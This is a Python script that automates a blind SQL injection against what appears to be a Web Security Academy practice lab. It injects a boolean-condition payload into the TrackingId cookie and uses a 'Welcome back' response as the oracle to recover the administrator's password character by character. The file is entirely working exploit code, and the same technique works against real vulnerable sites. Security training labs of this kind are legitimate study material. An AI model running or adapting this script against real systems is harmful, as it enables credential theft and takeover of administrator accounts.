import requests
import string

# === CONFIG ===
TARGET_URL = "https://0afb004b0341a7f08044440900b700a0.web-security-academy.net/"
COOKIE_TRACKING_ID = "3lr8p9sV0xKjkVFm"
COOKIE_SESSION = "HE6FbGgLZz3LaldNytXyXiPrvdbr571n"
SUCCESS_TEXT = "Welcome back"  # <- This is the indicator of TRUE

# === SETTINGS ===
CHARS = string.ascii_lowercase + string.digits
MAX_LENGTH = 30


def extract_password():
    password = ""
    print("[*] Extracting administrator password...")

    for position in range(1, MAX_LENGTH + 1):
        found = False
        for char in CHARS:
            payload = f"{COOKIE_TRACKING_ID}' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),{position},1)='{char}'--"
            
            cookies = {
                "TrackingId": payload,
                "session": COOKIE_SESSION
            }

            response = requests.get(TARGET_URL + "filter?category=Gifts", cookies=cookies)

            if SUCCESS_TEXT in response.text:
                password += char
                print(f"[+] Found character at position {position}: {char} → {password}")
                found = True
                break
            else:
                print(f"[-] Tried {char} at position {position} → no match")

        if not found:
            print(f"[!] No match found at position {position}, ending extraction.")
            break

    return password


if __name__ == "__main__":
    final_password = extract_password()
    print(f"[✓] Done. Administrator password: {final_password}")
